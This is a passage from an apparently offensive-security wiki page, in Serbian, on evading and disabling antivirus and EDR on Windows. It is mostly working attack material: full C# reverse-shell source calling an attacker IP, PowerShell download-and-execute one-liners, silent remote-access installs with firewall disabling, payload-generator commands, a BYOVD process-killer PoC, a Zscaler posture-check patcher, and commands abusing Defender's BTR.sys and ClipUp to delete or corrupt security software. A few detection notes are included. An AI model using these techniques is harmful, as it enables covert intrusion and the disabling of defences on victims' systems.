## <span class="translation-source-anchor" id="korišćenje-pouzdanog-softvera"></span><span class="translation-source-anchor" id="using-trusted-software"></span>Коришћење поузданог софтвера

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Chrome удаљена радна површина

Kao što je opisano u [**ovom blogu**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), lako je samo instalirati Chrome Remote Desktop na računar žrtve, a zatim ga preuzeti i održati pristup:<sup>[[35]](#references)</sup>
1. Preuzmite sa https://remotedesktop.google.com/,, kliknite na „Set up via SSH“, a zatim kliknite na MSI datoteku za Windows da biste je preuzeli.
2. Pokrenite instalacioni program neprimetno na računaru žrtve (potrebna su administratorska prava): `msiexec /i chromeremotedesktophost.msi /qn`
3. Vratite se na stranicu Chrome Remote Desktop i kliknite na „Next“. Čarobnjak će zatim zatražiti autorizaciju; kliknite na dugme „Authorize“ da biste nastavili.
4. Izvršite dostavljenu komandu uz neophodna prilagođavanja: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (parametar `--pin` postavlja PIN bez korišćenja grafičkog interfejsa).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Napredno izbegavanje detekcije

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Izbegavanje detekcije je veoma složena tema; ponekad morate da uzmete u obzir mnogo različitih izvora telemetrije u jednom sistemu, pa je gotovo nemoguće ostati potpuno neotkriven u zrelim okruženjima.

Svako okruženje u kojem delujete imaće svoje prednosti i slabosti.

Toplo vam preporučujem da pogledate ovo predavanje korisnika [@ATTL4S](https://twitter.com/DaniLJ94) kako biste stekli početno znanje o naprednijim tehnikama izbegavanja detekcije.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Ovo je još jedno odlično predavanje korisnika [@mariuszbit](https://twitter.com/mariuszbit) o višeslojnom izbegavanju detekcije.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="stare-tehnike"></span><span class="translation-source-anchor" id="old-techniques"></span>**Starije tehnike**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Proverite koje delove Defender prepoznaje kao zlonamerne**

Možete koristiti [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), koji će **uklanjati delove binarne datoteke** dok ne **otkrije koji deo Defender** prepoznaje kao zlonameran i izdvojiti ga za vas.\
Još jedan alat koji radi **istu stvar je** [**avred**](https://github.com/dobin/avred), a usluga je dostupna na otvorenom vebu na [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### **Telnet server**

Do Windowsa 10, svi Windows sistemi imali su **Telnet server** koji ste mogli da instalirate (kao administrator) ovako:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Podesite da se **pokreće** pri pokretanju sistema i sada ga **pokrenite** :

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Promenite Telnet port** (radi prikrivanja) i onemogućite zaštitni zid:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Preuzmite ga sa: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (potrebne su vam binarne datoteke za preuzimanje, ne instalacioni program)

**NA RAČUNARU DOMAĆINU**: Pokrenite _**winvnc.exe**_ i konfigurišite server:

- Omogućite opciju _Disable TrayIcon_
- Postavite lozinku u polju _VNC Password_
- Postavite lozinku u _View-Only Password_

Zatim premestite binarnu datoteku _**winvnc.exe**_ i **novokreiranu** datoteku _**UltraVNC.ini**_ u **žrtvin**

#### <span class="translation-source-anchor" id="obrnuta-konekcija"></span><span class="translation-source-anchor" id="reverse-connection"></span>**Obrnuta veza**

**Napadač** treba da **pokrene na** svom **računaru** binarnu datoteku `vncviewer.exe -listen 5900` kako bi bio **spreman** da prihvati obrnutu **VNC vezu**. Zatim, na **žrtvinom** računaru: Pokrenite demon winvnc komandom `winvnc.exe -run` i pokrenite `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**UPOZORENJE:** Da biste ostali neprimećeni, ne smete da radite nekoliko stvari

- Nemojte pokretati `winvnc` ako je već pokrenut jer ćete aktivirati [iskačući prozor](https://i.imgur.com/1SROTTl.png). Proverite da li je pokrenut pomoću `tasklist | findstr winvnc`
- Nemojte pokretati `winvnc` bez datoteke `UltraVNC.ini` u istom direktorijumu jer će se otvoriti [prozor sa podešavanjima](https://i.imgur.com/rfMQWcf.png)
- Nemojte pokretati `winvnc -h` radi pomoći jer ćete aktivirati [iskačući prozor](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Preuzmite ga sa: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

U GreatSCT-u:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Sada **pokrenite slušač** pomoću `msfconsole -r file.rc` i **izvršite** **XML sadržaj** pomoću:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Trenutni Defender će veoma brzo prekinuti proces.**

### <span class="translation-source-anchor" id="kompajliranje-našeg-reverse-shell-a"></span><span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Kompajliranje sopstvene obrnute ljuske

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="prvi-c-revershell"></span><span class="translation-source-anchor" id="first-c-revershell"></span>Prva C# obrnuta ljuska

Kompajlirajte je pomoću:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Koristite je pomoću:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-korišćenjem-kompajlera"></span><span class="translation-source-anchor" id="c-using-compiler"></span>Korišćenje C# kompajlera

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Automatsko preuzimanje i izvršavanje:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Spisak C# obfuskatora: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="primer-korišćenja-pythona-za-izradu-injektora"></span><span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Primer korišćenja Pythona za pravljenje injektora:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="drugi-alati"></span><span class="translation-source-anchor" id="other-tools"></span>Ostali alati

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="više"></span><span class="translation-source-anchor" id="more"></span>Još

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--uništavanje-avedr-a-iz-kernel-prostora"></span><span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Donesite sopstveni ranjivi upravljački program (BYOVD) – onesposobljavanje antivirusnih i EDR rešenja iz prostora jezgra

Storm-2603 je koristio mali konzolni alat poznat kao **Antivirus Terminator** da onemogući zaštitu krajnjih tačaka pre nego što postavi ransomware. Alat donosi **sopstveni ranjivi, ali *potpisani* upravljački program** i zloupotrebljava ga za izvršavanje privilegovanih operacija u prostoru jezgra koje čak ni antivirusne usluge zaštićene funkcijom Protected-Process-Light (PPL) ne mogu da blokiraju.<sup>[[12]](#references)</sup>

Ključne pouke
1. **Potpisani upravljački program**: Datoteka koja se isporučuje na disk je `ServiceMouse.sys`, ali binarna datoteka je legitimno potpisani upravljački program `AToolsKrnl64.sys` kompanije Antiy Labs, iz njihovog „System In-Depth Analysis Toolkit“. Pošto upravljački program ima važeći Microsoftov potpis, učitava se čak i kada je omogućena provera potpisa upravljačkih programa (DSE).
2. **Instalacija usluge**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Prvi red registruje upravljački program kao **uslugu jezgra** , a drugi ga pokreće, čime `\\.\ServiceMouse` postaje dostupan iz korisničkog prostora.
3. **IOCTL-ови које управљачки програм излаже**
   | IOCTL kôd | Mogućnost                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Prekinuti bilo koji proces prema PID-u (koristi se za gašenje usluga Defender/EDR) |
   | `0x990000D0` | Obrisati bilo koju datoteku sa diska |
   | `0x990001D0` | Isći iz upravljačkog programa i ukloniti uslugu |

   Minimalni C dokaz koncepta:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Zašto ovo funkcioniše**: BYOVD u potpunosti zaobilazi zaštite korisničkog režima; kôd koji se izvršava u prostoru jezgra može da otvori *zaštićene* procese, prekine ih ili menja objekte jezgra, bez obzira na PPL/PP, ELAM ili druge funkcije ojačane zaštite.

Otkrivanje / ublažavanje
•  Omogućite Microsoftovu listu blokiranih ranjivih upravljačkih programa (`HVCI`, `Smart App Control`) kako bi Windows odbio učitavanje datoteke `AToolsKrnl64.sys`.
•  Pratite kreiranje novih usluga *jezgra* i upozorite kada se upravljački program učita iz direktorijuma u koji svi mogu da upisuju ili nije na listi dozvoljenih.
•  Pratite ručke iz korisničkog režima ka prilagođenim objektima uređaja, nakon kojih slede sumnjivi pozivi `DeviceIoControl`.

### <span class="translation-source-anchor" id="zaobilaženje-zscaler-client-connector-provera-stanja-uređaja-izmenom-binarnih-datoteka-na-disku"></span><span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Zaobilaženje provera stanja uređaja u Zscaler Client Connector-u izmenom binarne datoteke na disku

Zscalerov **Client Connector** lokalno primenjuje pravila o stanju uređaja i oslanja se na Windows RPC za prenošenje rezultata drugim komponentama. Dva slaba izbora u dizajnu omogućavaju potpuno zaobilaženje:

1. Procena stanja uređaja odvija se **u potpunosti na klijentskoj strani** (serveru se šalje logička vrednost).
2. Interni RPC krajnji elementi samo proveravaju da li je izvršna datoteka koja se povezuje **potpisana od strane kompanije Zscaler** (pomoću `WinVerifyTrust`).<sup>[[11]](#references)</sup>

**Zakrpom četiri potpisane izvršne datoteke na disku** oba mehanizma mogu se neutralisati:

| Binarna datoteka | Izmenjena prvobitna logika | Rezultat |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Uvek vraća `1`, pa svaka provera prolazi |
| `ZSAService.exe` | Indirektni poziv funkcije `WinVerifyTrust` | Zamenjeno instrukcijama NOP ⇒ svaki proces (čak i nepotpisan) može da se poveže na RPC cevi |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Zamenjeno instrukcijama `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Provere integriteta tunela | Zaobiđene |

Odlomak minimalnog zakrpljivača:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Nakon zamene originalnih datoteka i ponovnog pokretanja servisnog steka:

* **Sve** provere stanja uređaja prikazuju **zeleno/usklađeno** stanje.
* Nepotpisane ili izmenjene binarne datoteke mogu da otvore RPC krajnje elemente imenovanih cevi (npr. `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Kompromitovani host dobija neograničen pristup internoj mreži definisanoj Zscaler pravilima.

Ova studija slučaja pokazuje kako se odluke o poverenju donete isključivo na klijentskoj strani i jednostavne provere potpisa mogu zaobići pomoću nekoliko izmena bajtova.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-zloupotreba-pouzdane-funkcionalnosti"></span><span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Zloupotreba pouzdanih funkcija Microsoft Defendera u `BTR.sys`

Defenderov upravljački program za **uklanjanje prilikom pokretanja sistema** koristan je primer koji predstavlja suprotnost klasičnom BYOVD-u. `BTR.sys` je legitimna Microsoftova komponenta za sanaciju, potpisana od strane Microsofta, bez greške koja omogućava oštećenje memorije i bez IOCTL interfejsa; međutim, nakon sticanja administratorskog pristupa i privilegije `SeLoadDriverPrivilege`, operater može da falsifikuje njegovu privatnu transakciju za sanaciju i tako dobije predviđene operacije nad datotekama i registrom u Ring-0 režimu. Ovo je **mehanizam za neutralisanje AV/EDR-a nakon kompromitovanja sistema, a ne za početni pristup ili eskalaciju privilegija**, a upravljački program može se izdvojiti iz resursa `BOOTTIMETOOL` u sopstvenoj datoteci ciljnog sistema `MpEngine.dll`, umesto da se uveze upadljiv upravljački program treće strane.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="priprema-jednokratnog-drajvera"></span><span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Priprema jednokratnog upravljačkog programa

Defender obično izbacuje resurs kao nasumičnu datoteku `[a-z]{8}.sys` i registruje kernel servis sličnog imena. `DriverEntry` čita vrednost `Args` servisa, otvara navedeni NTFS ADS, dešifruje i proverava listu radnji, upisuje povratne informacije i, nakon uspešnog izvršavanja, vraća `0xC0000056` (`STATUS_DELETE_PENDING`) kako bi se upravljački program učitao, umesto da ostane rezidentan. Lažirani servis ima sledeće karakteristične vrednosti.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Tok `:changelist` sadrži jedan RC4-šifrovani blok. Analizirane verzije ponovo koriste fiksni ključ od 256 bajtova, pa šifrovanje ne predstavlja granicu za autorizaciju. Važeći tekst u otvorenom obliku ima globalno zaglavlje od 24 bajta (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC zaglavlja i ID transakcije izveden iz sadržaja), a zatim putanju za povratne informacije u UTF-16 formatu, završenu nulom, i proizvoljan broj stavki. Svaka stavka ima zaglavlje od 16 bajtova (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) i podatke specifične za radnju, koji se završavaju sa **tačno četiri NUL bajta**. Svako područje zaglavlja/podataka proverava se zasebno pomoću polinoma CRC-32 `0xEDB88320`, početnog stanja `0xFFFFFFFF` i **bez završnog XOR-a** (`~CRC32`); stanje CRC-a se resetuje za svako područje.<sup>[[36]](#references)[[37]](#references)</sup>

Prihvaćeni ID-jevi radnji izlažu sledeće primitivne kernel operacije.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Podaci stavke | Rezultat |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Brisanje datoteke, uključujući i zaključanu datoteku |
| 2 | `[UTF-16 path]` | Uklanjanje praznog direktorijuma |
| 3 | `[Flags][source][destination]` | Premeštanje datoteke na zaštićenu putanju koju je izabrao napadač; prazno odredište znači brisanje |
| 4 | `[Flags][key path]` | Rekurzivno brisanje ključa registratora |
| 5 | `[Flags][key path + "\\" + value]` | Brisanje vrednosti registratora |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Kreiranje/ažuriranje vrednosti registratora i kreiranje nepostojećih putanja ključa |

Za radnje 5 i 6, separator ključa i vrednosti u prenetim podacima čine **dve uzastopne obrnute kose crte**; uobičajeno formatirana putanja neće biti ispravno razdvojena. Datoteka s povratnim informacijama uglavnom odražava zahtev, ali prva četiri bajta podataka svake stavke postaju njen rezultujući `NTSTATUS`. Kod radnji 1 i 2, koje nemaju početno polje zastavica, BTR premešta putanju u četiri rezervisana završna bajta kako bi napravio prostor za taj status.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="radni-tok-btr_cli-i-period-ranog-pokretanja"></span><span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Tok rada `BTR_CLI` i period ranog pokretanja

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) sprovodi ceo postupak: izdvaja `BTR.sys` iz lokalnog programa Defender, kreira `<random>.sys:changelist` i tok za povratne informacije, serijalizuje, izračunava kontrolne sume i šifruje povezane radnje, direktno kreira ključ servisa u registratoru, a zatim poziva `NtLoadDriver` za `-trigger now` ili ga ostavlja kao upravljački program koji se pokreće pri pokretanju sistema za `-trigger boot`. Direktno pripremanje registratora zaobilazi uobičajenu SCM putanju `CreateServiceW` i zato **ne** generiše događaj instalacije servisa ID 7045. Артефакти покренути при подизању система могу се касније уклонити помоћу `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` није употребљив јер BTR обавља улазно-излазне операције над датотекама из `DriverEntry` пре него што стек за складиштење и веза `SystemRoot` постану спремни. `Start=1` уз групу високог приоритета `Boot Bus Extender` уместо тога извршава се у фази 1: NTFS је употребљив, али многи безбедносни драјвери који се покрећу при стартовању система и EDR услуге у корисничком режиму још нису иницијализовани. Филтери који се покрећу при стартовању система, као што је `WdFilter`, можда су већ учитани, али BTR може да уклони њихове бинарне датотеке или конфигурацију услуга пре следећег покретања и да обрише извршне датотеке услуга пре него што их SCM покрене. ELAM не затвара ову празнину јер се BTR покреће након процене драјвера при покретању и има важећи Microsoft потпис.<sup>[[36]](#references)</sup>

Више радњи се извршава у једној трансакцији. PoC додаје као прву радњу Action 1 за унапред задату путању `\SystemRoot\Temp\BootClean.log`: BTR креира ову евиденцију, затим обрађује сопствени захтев за брисање и уклања је пре него што се искључи. Тиме се смањује количина доказа, док смештање повратних информација у `<random>.sys:<random>.dat` омогућава заједничко уклањање драјвера и оба тока.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="korelacije-sa-visokim-signalom"></span><span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Корелације за детекцију са високим степеном поузданости

Правила заснована само на потписима и Microsoft-ова листа блокираних рањивих драјвера не решавају злоупотребу предвиђене функционалности BTR-а. Предност дајте овим корелацијама понашања, уз разликовање легитимног порекла Defender-а од произвољног програма за покретање.<sup>[[36]](#references)</sup>

- **Sysmon 15:** Креирање `.sys:changelist` универзално је за припрему BTR-а. ADS `.dat` придружен истој датотеци `.sys` посебно је сумњив јер легитимни Defender обично смешта повратне информације испод `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 без System 7045:** корелишите директно креирање `HKLM\SYSTEM\CurrentControlSet\Services\<random>` који садржи `Args=...:changelist` и `Group=Boot Bus Extender` са одсуством одговарајућег догађаја инсталације у SCM-у.
- **Sysmon 6 -> 23:** корелишите учитавање познатог BTR драјвера који није из порекла Defender-а са накнадним брисањем датотеке приписаним процесу `System`/PID 4, нарочито када су у питању безбедносне бинарне датотеке.
- **Sysmon 11 -> 23:** упозорите на брзо креирање и брисање датотеке `\SystemRoot\Temp\BootClean.log` које обавља `System`/PID 4.
- Ограничите и ревидирајте доделу/омогућавање привилегије `SeLoadDriverPrivilege`; сам Microsoft потпис није довољан разлог за поверење када драјвер безбедносног алата припреме `cmd.exe`, PowerShell или непознат процес.

## <span class="translation-source-anchor" id="zloupotreba-protected-process-light-ppl-za-menjanje-avedr-a-pomoću-lolbin-ova"></span><span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Злоупотреба Protected Process Light (PPL) за ометање AV/EDR-а помоћу LOLBIN-а

Protected Process Light (PPL) спроводи хијерархију потписа/нивоа, тако да само заштићени процеси истог или вишег нивоа могу да ометају једни друге. Са офанзивне стране, ако можете легитимно да покренете бинарну датотеку са омогућеним PPL-ом и контролишете њене аргументе, можете да претворите безопасну функционалност (нпр. евидентирање) у ограничену, примитиву за упис уз подршку PPL-а у заштићене директоријуме које користе AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

Шта је потребно да би процес радио као PPL
- Циљна EXE датотека (и све учитане DLL датотеке) морају бити потписане EKU-ом који подржава PPL.
- Процес мора бити креиран помоћу CreateProcess са заставицама: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Мора се затражити компатибилан ниво заштите који одговара потписнику бинарне датотеке (нпр. `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` за потписнике противзлонамерног софтвера, `PROTECTION_LEVEL_WINDOWS` за Windows потписнике). Погрешни нивои доводе до неуспеха при креирању.

Погледајте и шири увод у PP/PPL и заштиту LSASS-а овде:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Алати за покретање
- Помоћни програм отвореног кода: CreateProcessAsPPL (бира ниво заштите и прослеђује аргументе циљном EXE-у):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Образац употребе:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN примитив: ClipUp.exe
- Потписана системска бинарна датотека `C:\Windows\System32\ClipUp.exe` покреће саму себе и прихвата параметар за уписивање датотеке евиденције на путању коју задаје позивалац.
- Када се покрене као PPL процес, уписивање датотеке се обавља уз подршку PPL-а.
- ClipUp не може да обради путање које садрже размаке; користите кратке путање 8.3 за приступ уобичајено заштићеним локацијама.

Помоћни алати за кратке путање 8.3
- Прикажите кратке називе: покрените `dir /x` у сваком надређеном директоријуму.
- Изведите кратку путању у cmd-у: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Ланац злоупотребе (апстрактно)
1) Покрените LOLBIN који подржава PPL (ClipUp) са опцијом `CREATE_PROTECTED_PROCESS` помоћу покретача (нпр. CreateProcessAsPPL).
2) Проследите ClipUp-у аргумент за путању до датотеке евиденције да бисте принудно креирали датотеку у заштићеном директоријуму антивирусног програма (нпр. Defender Platform). По потреби користите кратке називе 8.3.
3) Ако је циљна бинарна датотека током рада обично отворена/закључана од стране антивирусног програма (нпр. MsMpEng.exe), закажите упис при покретању система, пре него што се антивирус покрене, тако што ћете инсталирати услугу за аутоматско покретање која се поуздано покреће раније. Проверите редослед покретања помоћу Process Monitor-а (евидентирање покретања).
4) При поновном покретању, упис подржан PPL-ом обавља се пре него што антивирус закључа своје бинарне датотеке, чиме се оштећује циљна датотека и спречава покретање.

Пример позива (путање су изостављене/скраћене из безбедносних разлога):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Напомене и ограничења
- Не можете да контролишете садржај који ClipUp уписује, осим локације; овај примитив је погодан за оштећивање, а не за прецизно уметање садржаја.
- За инсталирање/покретање услуге и планирање поновног покретања потребна су права локалног администратора/SYSTEM-а.
- Време извршавања је пресудно: циљна датотека не сме бити отворена; извршавање при покретању система избегава закључавање датотека.

Индикатори детекције
